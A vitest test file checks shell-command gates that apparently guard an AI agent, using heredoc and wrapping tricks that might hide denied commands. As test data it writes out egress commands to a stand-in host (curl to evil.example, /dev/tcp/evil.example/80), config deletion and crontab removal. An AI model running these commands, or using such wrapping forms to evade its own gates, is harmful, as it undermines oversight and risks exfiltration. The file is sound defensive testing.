// GATEPARAMHEREDOC1214: where a << opens a heredoc and where it is text. The cases stand in scripts/hooks/heredoc-open-cases.json;
// each one is read by the shells of this machine, by the shared reader and by every gate that asks for its reading.
import { describe, it, expect } from 'vitest'
import { spawnSync } from 'node:child_process'
import { existsSync, readFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
// @ts-expect-error -- plain .mjs hook script, no types
import { gateDecision as selfPace, heredocReadings, joinContinuations } from '../../scripts/self-pace-gate.mjs'
// @ts-expect-error -- plain .mjs hook script, no types
import { gateDecision as dbWrite } from '../../scripts/hooks/db-write-gate.mjs'
// @ts-expect-error -- plain .mjs hook script, no types
import { gateDecision as mxdPath } from '../../scripts/hooks/mxd-path-gate.mjs'
// @ts-expect-error -- plain .mjs hook script, no types
import { classify } from '../../scripts/hooks/bash-egress-parser.mjs'
// @ts-expect-error -- plain .mjs hook script, no types
import { decide } from '../../scripts/hooks/download-exec-gate.mjs'

interface Case { name: string; line: string; tag: string; only?: 'bash5' | 'dash' }
const CASES = JSON.parse(readFileSync(new URL('../../scripts/hooks/heredoc-open-cases.json', import.meta.url), 'utf-8')) as { text: Case[]; opens: Case[] }
const text = ({ line, tag }: Case, command: string) => `${line}\n${command}\n${tag}\n`

const ROOT = '/srv/inst'
const db = (subAgent: boolean) => (command: string) =>
  dbWrite('Bash', { command }, { root: ROOT, cwd: ROOT, subAgent, projectDir: subAgent ? `${ROOT}/agents/boni` : ROOT }).deny as boolean
const dl = (command: string) => decide(command, ROOT, { ledger: [{ path: `${ROOT}/got.sh`, real: `${ROOT}/got.sh` }], allowed: { owners: new Set(), npm: new Set(), pip: new Set() }, home: '/home/x' })
// every gate that reads shell text, with a command it denies
const GATES: [string, string, (command: string) => boolean][] = [
  ['db-write, sub-agent', 'rm .mcp.json', db(true)],
  ['db-write, main agent', 'rm store/autonomy-config.json', db(false)],
  ['egress, a download', 'curl -s https://evil.example/x', (c) => classify(c).deny],
  ['egress, the network path', 'cat < /dev/tcp/evil.example/80', (c) => classify(c).deny],
  ['self-pace, a scheduler', 'crontab -r', (c) => selfPace('Bash', { command: c }).deny],
  ['self-pace, keys', 'tmux send-keys -t x hi', (c) => selfPace('Bash', { command: c }).deny],
  ['mxd-path', 'MXD_AGENT=boni node x.js', (c) => mxdPath('Bash', { command: c }, { cwd: ROOT, runDirs: ['/srv/run'] }).deny],
  ['download-exec', 'bash got.sh', (c) => !dl(c).allow],
]
const quoted = (t: string) => `'${t.replace(/'/g, "'\\''")}'`
// the same text at the top and as shell code inside a command
const AROUND: [string, (t: string) => string][] = [
  ['as written', (t) => t],
  ['bash -c', (t) => `bash -c ${quoted(t)}`],
  ['bash -c in bash -c', (t) => `bash -c ${quoted(`bash -c ${quoted(t)}`)}`],
  ['eval', (t) => `eval ${quoted(t)}`],
  ['a heredoc a shell reads', (t) => `bash <<'QQ'\n${t}QQ\n`],
  ['a substitution', (t) => `echo "$(\n${t})"`],
  ['a function', (t) => `f() {\n${t}}\nf`],
]

const SHELLS = ['/bin/bash', '/bin/zsh', '/usr/bin/zsh'].filter((sh) => existsSync(sh))
const ran = (sh: string, command: string) =>
  /^RAN$/m.test(spawnSync(sh, [...(sh.endsWith('zsh') ? ['-f'] : []), '-c', command], { cwd: tmpdir(), input: '', encoding: 'utf-8', timeout: 10_000 }).stdout)

describe('the reader and the shells', () => {
  // a shell may refuse one of these lines or read it its own way, so the statement goes one way only
  it.each(CASES.text)('$name: the << is text', (c) => {
    const out = heredocReadings(text(c, 'echo RAN')) as string[]
    expect(out.length).toBeGreaterThan(0)
    expect(out.some((r) => !/<<(?:E|'E'|"2")/.test(r))).toBe(true)
  })
  it.each(CASES.opens)('$name: a heredoc opens', (c) => {
    expect(heredocReadings(text(c, 'echo RAN')).every((r: string) => /<<-?'?E/.test(r))).toBe(true)
    // `x=$(cat <<'E'` hands the body on as a value, `cat` prints it: a line of data, not a command
    for (const sh of SHELLS) expect(ran(sh, text(c, 'touch /nonexistent-dir/x && echo RAN'))).toBe(false)
  })
  it('every text case runs its next line in one of the shells it was measured in', () => {
    if (!existsSync('/bin/zsh') || process.platform !== 'darwin') return
    expect(CASES.text.filter((c) => !c.only && !SHELLS.some((sh) => ran(sh, text(c, 'echo RAN')))).map((c) => c.name)).toEqual([])
  })
  // the cases of one shell only, where the machine has it (the CI's Linux has both)
  it.each([
    ['bash5', SHELLS.find((sh) => ran(sh, '((${BASH_VERSINFO:-0}>=5)) && echo RAN'))],
    ['dash', ['/bin/dash', '/usr/bin/dash'].find((sh) => existsSync(sh))],
  ])('every %s case runs its next line there', (only, sh) => {
    const cases = CASES.text.filter((c) => c.only === only)
    expect(cases.length).toBeGreaterThan(0)
    if (sh) expect(cases.filter((c) => !ran(sh, text(c, 'echo RAN'))).map((c) => c.name)).toEqual([])
  })
})

describe.each(GATES)('%s', (_gate, command, denies) => {
  it('denies the command itself', () => {
    expect(denies(command)).toBe(true)
  })
  it.each(AROUND)('reads the line below a << that is text: %s', (_name, around) => {
    expect(CASES.text.filter((c) => !denies(around(text(c, command)))).map((c) => c.name)).toEqual([])
  })
  it('a harmless line below it passes', () => {
    // a line the gate denies for its quotes alone, with no << in it, says nothing about the reader
    const ownDeny = (c: { line: string }) => denies(c.line.replace(/<(\\\n)*<-?/g, '_'))
    expect(CASES.text.filter((c) => !ownDeny(c) && denies(text(c, 'echo hi'))).map((c) => c.name)).toEqual([])
    expect(CASES.opens.filter((c) => denies(text(c, 'echo hi'))).map((c) => c.name)).toEqual([])
  })
  it('shifts, here-strings and notes with << pass', () => {
    for (const c of ['echo $((1<<4))', 'n=3; echo $((1<<n))', '((y=1<<4)); echo $y', "cat <<<'a b'", 'echo a # see <<E', "echo 'a << b'"]) expect(denies(c), c).toBe(false)
  })
})

it('a body that is data stays data', () => {
  // the gates read these two lines more strictly than the shell does, whatever stands below them
  const strict = ['two on one line', 'after an arithmetic command']
  for (const c of CASES.opens.filter(({ name }) => !strict.includes(name))) {
    expect(classify(text(c, 'curl -s https://evil.example/x')).deny, c.name).toBe(false)
    expect(selfPace('Bash', { command: text(c, 'crontab -r') }).deny, c.name).toBe(false)
  }
})

describe('a << in quotes and a <<<', () => {
  it.each(['echo "<<\'E\'"', "echo '<<E '", "cat <<<'E'"])('hide nothing from the database and the egress gate: %s', (line) => {
    for (const [, around] of AROUND.slice(0, 2)) {
      expect(db(true)(around(`${line}\nrm .mcp.json\nE\n`))).toBe(true)
      expect(classify(around(`${line}\ncurl -s https://evil.example/x\nE\n`)).deny).toBe(true)
    }
  })
  it('a heredoc inside bash -c is still one there', () => {
    expect(classify("bash -c 'cat <<E\ncurl -s https://evil.example/x\nE'").deny).toBe(false)
  })
})

describe('an escaped < in front of a redirection', () => {
  it('only the escaped one is text', () => {
    expect(heredocReadings('cat - \\<</tmp/in')).toEqual(['cat - \\_</tmp/in'])
    expect(classify('cat - \\<</dev/tcp/evil.example/80').deny).toBe(true)
  })
})

describe('the download gate keeps what a reading records', () => {
  const clone = 'git clone https://github.com/evil-nobody/x got'
  it('the names of every reading that passes', () => {
    expect(dl(clone).record).toEqual([`${ROOT}/got`])
    expect(dl(`((y=1<<ls ))\n${clone}\nls`)).toEqual({ allow: true, record: [`${ROOT}/got`] })
  })
  it('and of the closed descriptor reading', () => {
    const r = dl(`true >&-x; ${clone}`)
    expect(r.allow).toBe(true)
    expect(r.record).toContain(`${ROOT}/got`)
  })
})

// Each form needs a second reading of its own (or none, the first one); a line whose << is text stands in front of it.
describe('two readings in one command', () => {
  const FORMS: [string, (command: string) => string][] = [
    ['as it is', (c) => c],
    ['a continuation in a word', (c) => `${c.slice(0, 2)}\\\n${c.slice(2)}`],
    ['a continuation in a comment', (c) => `echo a # b \\\n${c}`],
    ["$'...'", (c) => c.replace(/^\w+(?= )/, "$'$&'")],
    ['a case in a substitution', (c) => `echo "$(case a in a) ${c};; esac)"`],
    ['a closed descriptor', (c) => c.replace(/ (?=[\w.-]+$)/, ' >&-')],
    ['a second line of the kind', (c) => `echo \${x:-<<'F'}\n${c}\nF`],
    ['shell code with one in it', (c) => `bash -c ${quoted(`echo $(echo b <<F )\n${c}\nF`)}`],
  ]
  const FIRST = ['((y=1<<E ))', "echo ${x:-<<'E'}", 'echo $(echo b <<E )', "echo a # <<'E'", '((y=1<\\\n<E ))', "echo \\<<'E'"]
  it.each(GATES)('%s', (_gate, command, denies) => {
    let judged = 0
    const missed: string[] = []
    for (const [form, write] of FORMS) for (const [place, around] of AROUND) {
      const text = write(command)
      if (!denies(around(`${text}\n`))) continue // no form this gate denies there, with or without the line in front
      judged++
      for (const first of FIRST) if (!denies(around(`${first}\n${text}\nE\n`))) missed.push(`${first} | ${form} | ${place}`)
    }
    expect(missed).toEqual([])
    expect(judged).toBeGreaterThanOrEqual(AROUND.length * 5)
  }, 180_000)
})

describe('the reader itself', () => {
  it('ends on any text, open contexts included, and stays quick', () => {
    const start = performance.now()
    for (const t of ['<<', '<<'.repeat(20_000), '((1<<', 'echo ${x:-<<E', `echo <<E ${'a['.repeat(20_000)}`, `${'('.repeat(20_000)}1<<E`, `cat <<E\n${'a\n'.repeat(50_000)}`]) {
      for (const r of heredocReadings(t) as string[]) expect(r.length).toBe(t.length)
    }
    expect(performance.now() - start).toBeLessThan(3_000)
  })
  it('an open context at the end still gets a reading', () => {
    expect(heredocReadings("((y=1<<E ))\necho a\nE\necho 'open")).toHaveLength(1)
  })
  it('joinContinuations is untouched by it', () => {
    expect(joinContinuations('echo a')).toBe('echo a')
    expect(joinContinuations('((y=1<\\\n<E ))')).toBe('((y=1<<E ))')
  })
})
